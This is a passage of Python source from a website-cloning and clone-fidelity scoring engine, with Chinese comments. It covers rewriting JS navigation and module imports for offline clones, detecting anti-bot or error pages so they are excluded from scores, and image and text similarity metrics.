    匹配重叠者 —— 与 re.sub 的"最左、非重叠"语义逐位一致。lookbehind/\b
    在 match(pos) 时仍能看到 pos 之前的字符(sre 以串首为边界)。
    旧实现 4 趟全串正则, 以交替开头的模式无法用字面前缀加速, 3MB JS 每趟
    ~120ms; 锚点用 str.find(C 层快速子串查找), 几乎零成本。"""
    q = text.find(anchor)
    if q < 0:
        return text
    out, last, back = [], 0, len(lead)
    while q >= 0:
        for start in ((q - back, q) if q >= back else (q,)):
            if start < last:
                continue
            m = pattern.match(text, start)
            if m:
                out.append(text[last:start])
                out.append(m.expand(template))
                last = m.end()
                break
        q = text.find(anchor, max(q + 1, last))
    if not out:
        return text
    out.append(text[last:])
    return "".join(out)


# ES 模块相对说明符: import x from './chunk.js' / export * from '../y.js' / import('./z.js')。
# 模块被本地化到 /static/js/<名>.js 后, 相对说明符按本地目录解析, 原 CDN 目录里的兄弟模块全部 404
# (allbirds: Vite/Vue 主题 40 个 chunk 404, 应用不起, 手机端整页黄块)。字面量替换表只有绝对 URL, 改不到它们。
_MOD_SPEC_RE = re.compile(
    r"""((?:\bimport|\bexport)\s*(?:[\w$*{}\s,]{0,400}?\s*from\s*)?|\bimport\s*\(\s*)(['"])(\.{1,2}/[^'"\n]{1,300})\2""")


def rewrite_module_imports(text: str, module_url: str, lookup) -> str:
    """把模块里的相对 import/export 说明符按模块原地址绝对化, 命中资源池(lookup 返回本地路径)的改成本地路径。

    未命中(未采到的 chunk)原样保留; 非模块文件(没有 import/export 字样或没有 ./ ../)直接返回。"""
    if not module_url or not text or ("./" not in text) or ("import" not in text and "export" not in text):
        return text

    def rep(m):
        try:
            absolute = urljoin(module_url, m.group(3))
        except ValueError:
            return m.group(0)
        local = lookup(absolute)
        if not local or not isinstance(local, str):
            return m.group(0)
        return m.group(1) + m.group(2) + local + m.group(2)
    return _MOD_SPEC_RE.sub(rep, text)


def rewrite_js_navigation(text: str) -> str:
    """JS/内联脚本导航逃逸改写(见上方注释; 幂等, 可重复应用)。"""
    if "window.open(" in text:   # 模式以字面量开头, sre 自带前缀快速扫描
        text = JS_NAV_OPEN_RE.sub(r"window.__cloneNav(\1,'_\3')", text)
    text = _anchored_sub(JS_TOP_ASSIGN_RE, r"window.__cloneLoc('top').href = \1", text, "top.location")
    text = _anchored_sub(JS_TOP_HREF_RE, "window.__cloneLoc('top').href =", text, "top.location")
    text = _anchored_sub(JS_PARENT_LOC_RE, "window.__cloneLoc('parent').href =", text, "parent.location")
    return text

# 本页自跳转外站(SSO/会话同步: location.href = 'https://sso.x.com/sync?continue=' + location.href): 克隆页一加载就被
# 脚本带回原站(或评分时被离线守卫拦成空白页, zoom 交互轨 9 分)。改写为经 __cloneSelf 守卫: 无用户手势的跨源
# 自跳转不执行; 同源跳转与用户点击触发的跳转保持原生行为。守卫未注入的页面里退回原生 location(行为不变)。
SELF_NAV_GUARD_JS = r"""<script data-clone-preview="self-nav-guard">(function(){try{if(window.__cloneSelf)return;var go=function(v,how){try{var x=new URL(String(v),location.href);if(x.origin!==location.origin&&/^https?:$/.test(x.protocol)){var ua=navigator.userActivation;if(!(ua&&ua.isActive)){window.__cloneSelfBlocked=(window.__cloneSelfBlocked||0)+1;return;}}}catch(e){}if(how==='replace')location.replace(v);else if(how==='assign')location.assign(v);else location.href=v;};window.__cloneSelf={set href(v){go(v,'href');},get href(){return location.href;},replace:function(v){go(v,'replace');},assign:function(v){go(v,'assign');}};}catch(e){}})();</script>"""
_SELF_LOC_ASSIGN_RE = re.compile(r"(?:\bwindow\.|\bdocument\.|(?<![\w$.]))location(?:\.href)?\s*=(?!=)")
_SELF_LOC_CALL_RE = re.compile(r"(?:\bwindow\.|\bdocument\.|(?<![\w$.]))location\.(replace|assign)\(")
_LOCAL_LOCATION_RE = re.compile(
    r"\b(?:var|let|const)\s+(?:[\w$]+\s*(?:=[^,;]*)?,\s*)*location\b|\bfunction\b[^(){}]{0,60}\([^()]*\blocation\b[^()]*\)"
    r"|\([^()]*\blocation\b[^()]*\)\s*=>|\blocation\s*=>|\bcatch\s*\(\s*location\b")
_DECL_TAIL_RE = re.compile(r"(?:\bvar|\blet|\bconst|\bfunction)\s*$")


def rewrite_js_self_navigation(text: str) -> str:
    """本页 location 赋值/replace/assign 改走 __cloneSelf 守卫(见 SELF_NAV_GUARD_JS; 幂等)。"""
    if not text or "location" not in text:
        return text
    if _LOCAL_LOCATION_RE.search(text):
        return text   # 文件里有名为 location 的局部变量/形参: 赋值未必是导航, 整份不动

    def assign(m):
        if _DECL_TAIL_RE.search(text, max(0, m.start() - 12), m.start()):
            return m.group(0)   # 声明/形参里的同名变量(var location = …): 不是导航
        return "(window.__cloneSelf||location).href="

    def call(m):
        if _DECL_TAIL_RE.search(text, max(0, m.start() - 12), m.start()):
            return m.group(0)
        return f"(window.__cloneSelf||location).{m.group(1)}("
    text = _SELF_LOC_ASSIGN_RE.sub(assign, text)
    return _SELF_LOC_CALL_RE.sub(call, text)


_INLINE_SCRIPT_RE = re.compile(r"(<script\b(?P<attrs>[^>]*)>)(?P<body>.*?)(</script>)", re.I | re.S)


def rewrite_html_self_navigation(html: str) -> str:
    """HTML 里只改内联脚本体(可执行类型), 不碰可见文本与 JSON/模板脚本。"""
    if not html or "location" not in html:
        return html

    def rep(m):
        attrs = (m.group("attrs") or "").lower()
        t = re.search(r"\btype\s*=\s*[\"']?([^\"'\s>]+)", attrs)
        if t and t.group(1) not in ("text/javascript", "module", "application/javascript"):
            return m.group(0)
        body = m.group("body")
        if "location" not in body or "data-clone-preview" in attrs:
            return m.group(0)
        return m.group(1) + rewrite_js_self_navigation(body) + m.group(4)
    return _INLINE_SCRIPT_RE.sub(rep, html)

CSS_URL_RE = re.compile(r"url\(\s*(['\"]?)([^'\")]+)\1\s*\)", re.I)
# 同时覆盖 @import url(...) 与 @import "..." 两种语法
CSS_IMPORT_RE = re.compile(
    r"""@import\s+(?:url\(\s*['"]?(?P<u1>[^'")]+?)['"]?\s*\)|['"](?P<u2>[^'"]+)['"])""",
    re.I,
)
# image-set("a.png" 1x, url("b.png") 2x) 候选提取
CSS_IMAGE_SET_RE = re.compile(r"image-set\(\s*([^)]*?)\s*\)", re.I)

ASSET_SKIP_PREFIXES = ("data:", "blob:", "#", "%23", "javascript:", "mailto:", "tel:")  # %23: 编码后的片段引用(SVG url(#id))

# CAS 防污染: 这些类别的资源若返回 HTML 拦截页则拒绝入库
PROTECTED_CATEGORIES = {"css", "js", "img", "fonts", "media"}
HTML_INTERCEPT_TYPES = ("text/html", "application/xhtml+xml")

# 视为静态资产的 Playwright resource_type 集合(活体采集/离线评分共用)
ASSET_RESOURCE_TYPES = {"stylesheet", "script", "image", "font", "media", "other"}
_LIVE_BODY_TYPES = {"stylesheet", "script", "image", "font"}   # media 多为分段流(206), 不复用
# 脚本 fetch/xhr 取回的静态媒体(MSE 推流的 webm/mp4 分段、WebGL 场景/贴图、序列帧):
# 资源类型是 fetch/xhr 而非 media/image, 旧口径既不采集也不在评分时报缺失 —— 苹果类
# 产品页的滚动叙事视频整段在克隆里 404。按扩展名/内容类型认作资产
RUNTIME_ASSET_EXT_RE = re.compile(
    r"\.(?:mp4|m4v|webm|mov|m4s|m4a|mp3|aac|ogg|ogv|ts|m3u8|mpd|"
    r"png|jpe?g|gif|webp|avif|svg|ktx2?|basis|hdr|exr|glb|gltf|bin|drc|usdz|lsd|wasm|"
    r"woff2?|ttf|otf)$", re.I)
RUNTIME_ASSET_CTYPES = ("video/", "audio/", "image/", "model/", "font/",
                        "application/vnd.apple.mpegurl", "application/dash+xml",
                        "application/wasm")


def _is_runtime_asset(url: str, ctype: str = "") -> bool:
    """fetch/xhr 请求是否其实是静态资产(见 RUNTIME_ASSET_EXT_RE)。"""
    ctype = (ctype or "").split(";")[0].strip().lower()
    if ctype and ctype.startswith(RUNTIME_ASSET_CTYPES):
        return True
    return bool(RUNTIME_ASSET_EXT_RE.search(urlsplit(url).path or ""))


_GENERIC_NAME_RE = re.compile(r"[0-9a-z]*[0-9][0-9a-z]*", re.I)


def _distinctive_asset_name(name: str) -> bool:
    """文件名能否跨路径/跨任务唯一指认字节(全局名字索引的前提)。

    苹果类媒体目录里每段视频都叫 large.mp4 / small.webm, 名字索引按基名命中会把
    同页所有视频回补成同一段(airpods 首屏舞者视频变成耳机视频)。只认带内容哈希/
    版本串(含数字的 ≥6 位字母数字段)的长名; 通用名交给回源。"""
    stem = os.path.splitext(name or "")[0]
    if len(stem) < 10:
        return False
    return any(len(t) >= 6 for t in _GENERIC_NAME_RE.findall(stem))

# 瞬时 Playwright 会话错误特征: 与稳定克隆失败不同源, 值得换会话重跑一次
# 环境受阻识别: 目标站对爬虫的风控/限流/人机验证/登录墙。分两种:
#  - 基准页本身就是拦截页(Cloudflare 质询、"访问过于频繁"): 基准都不是真页面, 分数没有意义;
#  - 基准截图正常, 但采集过程中页面被风控脚本整页替换成拦截页(jd 高频跑分后的"内容太火爆"),
#    采集到的 DOM/快照就是拦截页, 两轨都塌(21 分)。
# 两种都不是引擎缺陷, 但混进均分会把引擎能力和环境波动搅在一起, 所以单独标记、不计入均分。
# 只认通用风控话术(各家 WAF/CDN/大站通用), 不按域名特判。
_BLOCK_STRONG = re.compile(
    r"访问(?:过于|太)?频繁|内容太火爆|当前页面异常|网络环境(?:存在)?异常|请求过于频繁|"
    r"安全验证|人机验证|滑动验证|拖动(?:下方)?滑块|请完成(?:下方)?验证|"
    r"Just a moment\.\.\.|Checking (?:if the site connection is secure|your browser)|"
    r"Attention Required|unusual traffic|are you a robot|verify (?:that )?you are (?:a )?human|"
    r"Access Denied|Too Many Requests|Request blocked|Pardon Our Interruption|"
    # Cloudflare/Turnstile 新版挑战页: "Verify you are human" 在挑战 iframe 里, 主文档只有这几句
    r"Performing security verification|Verifying you are human|Enable JavaScript and cookies to continue|"
    # 网关/CDN 错误页(上游超时、源站宕机): 克隆它没有意义, 分数不反映引擎能力
    r"Gateway time-?out|Bad gateway|Error code 5\d\d|Origin is unreachable|Web server is down|"
    r"Service (?:Temporarily )?Unavailable|"
    # 机器人管理(DataDome 等)的封禁页与按 IP 段临时封禁的错误体
    r"You (?:have been|are|were) blocked|has been blocked|(?:vor\u00fcbergehend|temporarily) (?:gesperrt|blocked)", re.I)
# 弱话术: 正常页面也常见(登录页本身就有"验证码"), 只在采集侧新出现、且整页文字很少时才算
_BLOCK_WEAK = re.compile(r"请稍后(?:再试|重试)|系统繁忙|请(?:先)?登录后|登录后(?:查看|访问)|验证码|切换账号|captcha", re.I)
_BLOCK_MAX_CHARS = 600
# 标题级话术: 风控/验证码页正文常是登录框(扫码/密码登录, 不含拦截话术), 但标题直说「验证码_xx」「安全验证」
_BLOCK_TITLE = re.compile(r"验证码|安全(?:验证|检查)|人机验证|风险验证|captcha|security check|just a moment|attention required|access denied", re.I)


def _short_text(text: str) -> str:
    """空白折叠成单空格(英文话术要靠空格匹配); 长度另按去空白计。"""
    return re.sub(r"\s+", " ", text or "").strip()


def _text_len(text: str) -> int:
    return len(text.replace(" ", ""))


def detect_blocked_page(original_text: str, captured_text: str = "", title: str = "") -> str:
    """返回环境受阻原因(空串 = 未受阻)。

    original_text: 基准截图时刻的可见文本; captured_text: 采集/回放出来的页面可见文本;
    title: 采集时主页面的 <title>。
    """
    orig = _short_text(original_text)
    cap = _short_text(captured_text)
    t = _short_text(title)
    if t and orig and _text_len(orig) <= _BLOCK_MAX_CHARS and getattr(config, "BLOCK_TITLE_CHECK", True):
        m = _BLOCK_TITLE.search(t)
        if m:
            return f"基准页即拦截页(标题「{t[:40]}」)"
    if orig and _text_len(orig) <= _BLOCK_MAX_CHARS:
        m = _BLOCK_STRONG.search(orig)
        if m:
            return f"基准页即拦截页({m.group(0)})"
    if cap and _text_len(cap) <= _BLOCK_MAX_CHARS and _text_len(cap) * 3 < max(_text_len(orig), 1):
        # 强话术: 采集文本骤缩到拦截页量级即可判(原站局部模块也可能带同样话术, 不要求基准里没有);
        # 弱话术: 必须是采集侧新出现的
        m = _BLOCK_STRONG.search(cap)
        if m:
            return f"采集中途被风控替换({m.group(0)})"
        m = _BLOCK_WEAK.search(cap)
        if m and m.group(0).lower() not in orig.lower():
            return f"采集中途被风控替换({m.group(0)})"
    return ""


class CloneUnresponsive(RuntimeError):
    """克隆页主线程无响应(脚本死循环/Promise 自旋): 后续任何 evaluate 都会永远挂起。"""


class TargetUnreachable(RuntimeError):
    """目标站网络层不可达(DNS/连接/超时): 不是引擎缺陷, 不重试、单独计数。"""


_TRANSIENT_ERROR_MARKS = (
    "Execution context was destroyed",
    "Target closed",
    "Target page, context or browser has been closed",
    "Browser has been closed",
    "Session closed",
    "net::ERR_ABORTED",
    "net::ERR_CONNECTION_RESET",
    "net::ERR_CONNECTION_CLOSED",
    "net::ERR_CONNECTION_REFUSED",
    "net::ERR_TIMED_OUT",
    "net::ERR_EMPTY_RESPONSE",
    "net::ERR_INTERNET_DISCONNECTED",
    "net::ERR_NAME_NOT_RESOLVED",
    "net::ERR_ADDRESS_UNREACHABLE",
    "Timeout 30000ms exceeded",
    "Timeout 45000ms exceeded",
    "Navigation failed because page was aborted",
)

# 克隆页 <base href> 剥离: 相对引用基准统一交由 page_dir 影子落盘机制管理
_BASE_TAG_RE = re.compile(r"<base\b[^>]*>", re.I)

# ---------------------------------------------------------------------------
# 诚实相似度 v2: 块级 NCC + 边缘 IoU + 可见文本召回率
# ---------------------------------------------------------------------------
def _text_tokens(text: str) -> set:
    """CJK 二元组 + 拉丁/数字词, 作为可见内容的指纹。"""
    tokens = set()
    text = text or ""
    cjk = re.findall(r"[\u4e00-\u9fff]", text)
    for i in range(len(cjk) - 1):
        tokens.add(cjk[i] + cjk[i + 1])
    if len(cjk) == 1:
        tokens.add(cjk[0])
    for word in re.findall(r"[A-Za-z0-9_]{2,}", text.lower()):
        tokens.add(word)
    return tokens


# 文本指纹快速签名: 评分只需要 |A|、|B|、|A∩B| 三个计数, 不必物化字符串集合。
#  - CJK 二元组编码为整数 (a<<16)|b(CJK 统一表意文字均在 BMP), 单字页编码为
#    字符码本身(<0x10000, 与二元组码域不相交), numpy 排序去重 + 有序求交;
#  - 拉丁词: 先 str.lower()(与旧口径同序, 保留非 ASCII 小写化产出 ASCII 的
#    边角语义), 再 ASCII 编码(非 ASCII → '?', 非词字符)+ 字节翻译表把非词
#    字符变空格 + bytes.split(), 取长度 ≥2 者 —— 与 findall([A-Za-z0-9_]{2,})
#    的最长连续串语义一致, 但全程 C 层, 无正则回溯。
# 两路词元互不相交(CJK vs ASCII), 计数相加即与旧 set 口径逐值一致。
_WORD_BYTES = frozenset(b"abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789_")
_WORD_TABLE = bytes(c if c in _WORD_BYTES else 32 for c in range(256))


def _token_sig(text: str):
    """返回 (cjk_codes, words): cjk_codes 为有序去重 ndarray, words 为 bytes 集合。"""
    text = text or ""
    words = {w for w in set(text.lower().encode("ascii", "replace").translate(_WORD_TABLE).split())
             if len(w) > 1}
    arr = _np.frombuffer(text.encode("utf-16-le", "surrogatepass"), dtype=_np.uint16)
    cjk = arr[(arr >= 0x4E00) & (arr <= 0x9FFF)].astype(_np.uint32)
    if len(cjk) == 1:
        codes = cjk
    else:
        codes = _np.unique((cjk[:-1] << 16) | cjk[1:])
    return codes, words


def _token_counts(orig_text: str, clone_text: str):
    """(|A|, |B|, |A∩B|) —— 与 _text_tokens 集合口径逐值一致。"""
    if _np is None:
        a, b = _text_tokens(orig_text), _text_tokens(clone_text)
        return len(a), len(b), len(a & b)
    ca, wa = _token_sig(orig_text)
    cb, wb = _token_sig(clone_text)
    inter = len(wa & wb)
    if len(ca) and len(cb):
        inter += len(_np.intersect1d(ca, cb, assume_unique=True))
    return len(ca) + len(wa), len(cb) + len(wb), inter


def text_overlap_score(orig_text: str, clone_text: str) -> float:
    """克隆页对原站可见文本的召回率(0~1)。"""
    n_a, n_b, inter = _token_counts(orig_text, clone_text)
    if not n_a:
        return 1.0 if not n_b else 0.7  # 原站本就无文本(纯图页面)时弱化
    return inter / n_a


def text_f_score(orig_text: str, clone_text: str, beta: float = 2.0) -> tuple:
    """文本 F-beta(默认 F2, 召回权重 4 倍于精确): 返回 (f, recall, precision)。

    旧口径只算召回 —— 克隆页多出的错误/残留文案(兜底壳、报错提示、未隐藏
    的模板)不扣分; F2 让多余内容受罚, 同时缺失内容仍是主要失分项。"""
    return _f_from_counts(*_token_counts(orig_text, clone_text), beta)  # type: ignore[call-arg]


def _f_from_counts(n_a: int, n_b: int, inter: int, beta: float = 2.0) -> tuple:
    if not n_a:
        v = 1.0 if not n_b else 0.7
        return v, v, v
    if not n_b:
        return 0.0, 0.0, 0.0
    recall = inter / n_a
    precision = inter / n_b
    if recall == 0 or precision == 0:
        return 0.0, recall, precision
    b2 = beta * beta
    return (1 + b2) * precision * recall / (b2 * precision + recall), recall, precision


SCORE_WIDTH = 512            # 评分画布宽度(等比缩放)
SCORE_SEGMENT = 512          # 纵向分段高度(每段一个 512×512 方块)
SCORE_MAX_HEIGHT = 512 * 12  # 评分覆盖的最大缩放后高度(超长页尾部不计)
SHOT_MAX_TEXTURE = 16000      # 单次 captureScreenshot 高度上限(Chromium GPU 纹理 16384)
LAYOUT_MAP_MAX = 4000         # 版面块图最多采集的块数
LAYOUT_FIX_MAX = 150          # 布局校准单次最多覆盖规则数


def layout_fix_css(orig_map, clone_map, min_dh=3, max_rules=LAYOUT_FIX_MAX):
    """两侧版面块图按结构路径对齐, 对高度不一致的"最深"块生成尺寸覆盖。

    同一路径且横向位置/宽度一致(容差 4px 或 2%)才视作同一块; 只取没有更深的
    失配后代的块(根因所在, 祖先的失配是被它撑出来的)。只处理克隆偏矮(补 min-height):
    偏高块若用 max-height+overflow:hidden 收回, 会把块内真实内容裁掉而分数反升
    (CI vitejs: 框架图标行整行被裁空、评分 +1.6) —— 以藏内容换对齐不可接受。
    返回 (css, 失配块数)。"""
    orig = {e[0]: tuple(e[1:5]) for e in orig_map or []}
    bad = {}
    for e in clone_map or []:
        k, y, h, x, w = e[:5]
        pb = e[5] if len(e) > 5 else 0
        o = orig.get(k)
        if o is None:
            continue
        oy, oh, ox, ow = o
        tol = max(4, 0.02 * ow)
        if abs(x - ox) > tol or abs(w - ow) > tol:
            continue
        if oh - h >= min_dh:
            bad[k] = (oh, h, pb)
    keys = sorted(bad)
    leaves = [k for i, k in enumerate(keys)
              if not (i + 1 < len(keys) and keys[i + 1].startswith(k + ">"))]
    rules = []
    for k in leaves[:max_rules]:
        oh, ch, pb = bad[k]
        rules.append(f"{k}{{min-height:{max(0, oh - pb)}px!important}}")
    return "\n".join(rules), len(leaves)
FIRST_SEGMENT_WEIGHT = 2.0   # 首段(首屏区域)权重


_PRIO_EXT = {
    ".css": 0,
    ".png": 1, ".jpg": 1, ".jpeg": 1, ".gif": 1, ".webp": 1, ".avif": 1, ".svg": 1,
    ".ico": 1, ".bmp": 1, ".mp4": 1, ".webm": 1, ".mp3": 1, ".ogg": 1,
    ".woff2": 3, ".woff": 3, ".ttf": 3, ".otf": 3, ".eot": 3,
    ".js": 4, ".mjs": 4, ".cjs": 4, ".map": 5,
}


_HEAD_OPEN_RE = re.compile(r"<head\b[^>]*>", re.I)
_META_CHARSET_RE = re.compile(
    r"""(<meta\b[^>]*?\bcharset\s*=\s*["']?)([\w.:-]+)""", re.I)


def _utf8_charset(html: str) -> str:
    """落盘一律 UTF-8, 页内 charset 声明随之改为 utf-8(含 http-equiv 形式)。
    DOM 序列化已是 Unicode, 保留原站 GBK 声明会让浏览器按 GBK 解码出乱码。

    原站只靠 HTTP 头声明编码(页内无 charset)、或声明被前置注入的脚本挤出前 1024 字节时, 本地服务/直接打开
    不带 charset 头, 浏览器按 windows-1252 解码, 中日韩文整页乱码(blizzard zh-tw)。此时在 <head> 起始处补
    <meta charset="utf-8">。"""
    html = _META_CHARSET_RE.sub(lambda m: m.group(1) + "utf-8", html)
    if getattr(config, "CHARSET_META_FIRST", True):
        m = _HEAD_OPEN_RE.search(html, 0, 4096)
        if m and not _META_CHARSET_RE.search(html, 0, 1024):
            html = html[:m.end()] + '<meta charset="utf-8">' + html[m.end():]
    return html


_STATIC_ATTR_RE = re.compile(
    r'<(?:img|link|source|video|audio|input|image)\b[^>]*?\s(src|href|poster|srcset|data-src)'
    r'\s*=\s*(?:"([^"]*)"|\'([^\']*)\')', re.I)


STATIC_LINK_REL_FILTER = os.environ.get("CLONER_STATIC_LINK_REL_FILTER", "1") != "0"
_LINK_REL_RE = re.compile(r"""\srel\s*=\s*(?:"([^"]*)"|'([^']*)'|([^\s>]+))""", re.I)


def _static_refs(html: str, base: str) -> dict:
    """未经采集脚本的 HTML(活体 frame DOM 等)静态提取资源引用, 结构同 COLLECT_ASSETS_JS 结果。

    只取样式与媒体, 不取 <script>: 活体 frame DOM 是固化快照, 它的脚本离线重跑只会再次
    把自己弹回宿主; 且 frame 的框架包混进工作区会污染主页面的模式识别(jd 登录框的
    Vue 包让 React 首页被判成 Vue)。"""
    urls, srcsets, raw_refs, seen = [], [], [], set()

    def _add(raw):
        raw = _html.unescape((raw or "").strip())
        if not raw or raw.startswith(ASSET_SKIP_PREFIXES) or raw.startswith(("#", "javascript:")):
            return
        absolute = _urljoin(base, raw)
        if urlsplit(absolute).path.lower().endswith((".js", ".mjs", ".cjs")):
            return   # modulepreload/preload 的脚本同样不取
        if absolute.startswith(("http://", "https://")) and absolute not in seen:
            seen.add(absolute)
            urls.append(absolute)
            raw_refs.append([raw, absolute])

    page_self = (base or "").split("#", 1)[0]
    for m in _STATIC_ATTR_RE.finditer(html or ""):
        attr, val = m.group(1).lower(), m.group(2) if m.group(2) is not None else m.group(3)
        if STATIC_LINK_REL_FILTER and m.group(0)[1:5].lower() == "link":
            # <link> 只取样式/图标/预载(与 COLLECT_ASSETS_JS 同口径): rel=alternate/canonical/hreflang
            # 指向的是其它语言/地区的整页 HTML(apple 一页 45 份 × ~450KB 当资产下载)
            end = (html or "").find(">", m.end())
            tag = (html or "")[m.start(): end if end > 0 else m.end()]
            rel = _LINK_REL_RE.search(tag)
            rel_v = (rel.group(1) or rel.group(2) or rel.group(3) or "").lower() if rel else ""
            if not any(k in rel_v for k in ("stylesheet", "icon", "preload", "prefetch")):
                continue
        if attr != "srcset" and page_self and \
                _urljoin(base, _html.unescape((val or "").strip())).split("#", 1)[0] == page_self:
            continue   # 页面自身地址(canonical/自引用)不是资产
        if attr == "srcset":
            srcsets.append(_html.unescape(val))
        else:
            _add(val)
    for raw, _absolute in parse_css_refs(html or "", base):
        _add(raw)
    return {"urls": urls, "srcsets": srcsets, "rawRefs": raw_refs}


def _mask_rects(path, rects):
    """按文档坐标把矩形区域涂成中灰(截图宽度即文档宽度, 越界自动裁)。"""
    with Image.open(path) as im:
        im.load()
        out = im.convert("RGB")
    draw = ImageDraw.Draw(out)
    w, h = out.size
    for x, y, rw, rh in rects:
        x0, y0, x1, y1 = max(0, x), max(0, y), min(w, x + rw) - 1, min(h, y + rh) - 1
        if x1 < x0 or y1 < y0:      # 越界/零面积(负尺寸、整块在截图上方或左侧)
            continue
        draw.rectangle([x0, y0, x1, y1], fill=(128, 128, 128))
    out.save(path)


def _frame_bounced(src: str, final: str, target: str) -> bool:
    """iframe 以顶级页面导航后是否被弹走: 换了主机, 或落回宿主目标页。"""
    a, b = urlsplit(src), urlsplit(final)
    host = lambda u: (u.hostname or "").lower().removeprefix("www.")
    if host(a) != host(b):
        return True
    t = urlsplit(target)
    norm = lambda u: (u.netloc.lower(), u.path.rstrip("/") or "/")
    return norm(b) == norm(t) and norm(a) != norm(t)


def _match_live_frame(src: str, live_frames: dict):
    """按 src 找宿主活体页里的子 frame DOM: 先全等, 再按主机+路径(frame 内可能改了查询串)。"""
    if src in live_frames:
        return live_frames[src]
    a = urlsplit(src)
    for u, html in live_frames.items():
        b = urlsplit(u)
        if (a.hostname or "").lower() == (b.hostname or "").lower() and \
                a.path.rstrip("/") == b.path.rstrip("/"):
            return html
    return None


def _asset_priority(url: str, live=()):
    """下载排队键: (未被活体加载, 类型优先级, URL)。

    活体渲染期浏览器真实加载过的资源最先; 其次 样式→图片/媒体→未知(图片 CDN 常见)
    →字体→脚本。字体排在图片后: 中文站单个 CSS 可声明数百个 @font-face 切片
    (多格式兜底), 若先于图片会吃光条目上限、首屏大图全空。"""
    path = urlsplit(url).path.lower()
    dot = path.rfind(".")
    ext = path[dot:] if dot > path.rfind("/") else ""
    return (0 if url in live else 1, _PRIO_EXT.get(ext, 2), url)


def _fit_width(im, width=SCORE_WIDTH, max_h=SCORE_MAX_HEIGHT):
    w, h = im.size
    nh = max(1, round(h * width / max(w, 1)))
    out = im.resize((width, nh))
    return out.crop((0, 0, width, min(nh, max_h)))


def _pad_to(im, height, fill=None):
    """补齐到指定高度: 用该图底行平均色填充 —— 缺失区域呈平坦, 被结构通道扣分。
    fill: 指定填充色(两图都超出内容的分段尾部用同一色, 见 _pad_pair)。"""
    w, h = im.size
    if h >= height:
        return im
    bottom = fill if fill is not None else im.crop((0, h - 1, w, h)).resize((1, 1)).getpixel((0, 0))
    canvas = Image.new(im.mode, (w, height), bottom)
    canvas.paste(im, (0, 0))
    return canvas


def _pad_pair(ra, rb, canvas_h):
    """两图补到分段整数倍高度。较短图到较长图高度之间仍用各自底行色(缺失/多余区域照样失分);
    两图都没有内容的分段尾部(纯补齐区)用同一色: 以前各用各的底行色, 底行差一点(页脚边线/抗锯齿)
    就让整片补齐区按"平坦块均值差 >4"判 0 —— Top1000 action.com 逐像素只差 0.13% 却被评 88.9
    (单段页 44% 是补齐区), 这类短页的低分是评分口径假象。"""
    height = max(ra.size[1], rb.size[1])
    ra, rb = _pad_to(ra, height), _pad_to(rb, height)
    if canvas_h <= height:
        return ra, rb
    w, h = ra.size
    fill = ra.crop((0, h - 1, w, h)).resize((1, 1)).getpixel((0, 0))
    return _pad_to(ra, canvas_h, fill), _pad_to(rb, canvas_h, fill)


def _src_pad_heights(size_a, size_b):
    """同宽两图在原始分辨率上先补到同一高度再缩放: 各自缩放时 round(h*512/w) 的取整
    让两图纵向比例差万分之几, 长页底部错开 1px, 逐块 NCC 对这种亚像素错位极敏感 ——
    内容逐像素相同、克隆只多 5px 的 qwik 被评成 93.2(裁齐后 100.0)。先补齐再缩放,
    相同内容落在相同网格上; 补齐区域与缩放后补齐同为底行均色, 缺失/多余照样失分。"""
    (wa, ha), (wb, hb) = size_a, size_b
    if wa != wb:
        return ha, hb
    h = max(ha, hb)
    return h, h


def _fit_padded(im, pad_h):
    if pad_h and pad_h > im.size[1]:
        im = _pad_to(im, pad_h)
    return _fit_width(im)


def _block_ncc(gray_a, gray_b, size=512, block=32) -> float:
    """块级归一化互相关: 双平坦且相近记 1, 一方有结构一方平坦记 0。

    注意不能用 ImageChops.multiply 计算协方差(那是除以 255 的混合运算),
    必须用原始像素值精确累加。numpy 可用时走向量化(实测 6-7 倍), 语义逐块一致。
    """
    if _np is not None:
        return _block_ncc_np(gray_a, gray_b, size, block)
    return _block_ncc_py(gray_a, gray_b, size, block)


def _block_ncc_np(gray_a, gray_b, size=512, block=32) -> float:
    return _block_ncc_arr(_np.asarray(gray_a, dtype=_np.float64).reshape(size, size),
                          _np.asarray(gray_b, dtype=_np.float64).reshape(size, size), size, block)


def _block_ncc_arr(arr_a, arr_b, size=512, block=32) -> float:
    """_block_ncc_np 的数组版(float64 size×size 视图), 逐块运算与其完全一致。"""
    return _ncc_finish(_ncc_prep(arr_a, size, block), arr_b, size, block)


def _ncc_blocks(arr, size, block):
    grid = size // block
    span = grid * block
    return arr[:span, :span].reshape(grid, block, grid, block).transpose(0, 2, 1, 3) \
              .reshape(grid * grid, block * block)


def _ncc_prep(arr_a, size=512, block=32):
    """NCC 中只依赖 a 图的量(块去均值、均值、方差): 参考图可跨调用复用。"""
    a = _ncc_blocks(arr_a, size, block)
    ma = a.mean(axis=1)
    da = a - ma[:, None]
    return da, ma, (da * da).sum(axis=1)


def _ncc_finish(prep, arr_b, size=512, block=32, valid_rows=None) -> float:
    """valid_rows: 本段内真实内容的行数(两图都没内容的纯补齐区不计入, 既不扣分也不白送分)。"""
    da, ma, va = prep
    if valid_rows is not None and valid_rows < size:
        grid = size // block
        keep_rows = max(1, -(-int(valid_rows) // block))
        keep = _np.arange(grid * grid) // grid < keep_rows
        da, ma, va = da[keep], ma[keep], va[keep]
        b = _ncc_blocks(arr_b, size, block)[keep]
        return _ncc_reduce(da, ma, va, b)
    b = _ncc_blocks(arr_b, size, block)
    return _ncc_reduce(da, ma, va, b)


def _ncc_reduce(da, ma, va, b) -> float:
    mb = b.mean(axis=1)
    db = b - mb[:, None]
    cov = (da * db).sum(axis=1)
    vb = (db * db).sum(axis=1)
    flat_a, flat_b = va < 4.0, vb < 4.0
    with _np.errstate(divide="ignore", invalid="ignore"):
        r = _np.clip(cov / _np.sqrt(va * vb), 0.0, 1.0)
    r = _np.where(flat_a & flat_b, (_np.abs(ma - mb) <= 4.0).astype(_np.float64),
                  _np.where(flat_a | flat_b, 0.0, r))
    w = 1.0 + _np.minimum(_np.sqrt(va), 60.0) / 30.0
    return float((r * w).sum() / max(float(w.sum()), 1e-6))


def _block_ncc_py(gray_a, gray_b, size=512, block=32) -> float:
    grid = size // block
    pa = list(gray_a.tobytes())   # L 模式: 1 字节/像素(getdata 已弃用)
    pb = list(gray_b.tobytes())
    scores, weights = [], []
    for by in range(grid):
        for bx in range(grid):
            x0, y0 = bx * block, by * block
            buf_a, buf_b = [], []
            for y in range(y0, y0 + block):
                base = y * size
                buf_a.extend(pa[base + x0:base + x0 + block])
                buf_b.extend(pb[base + x0:base + x0 + block])
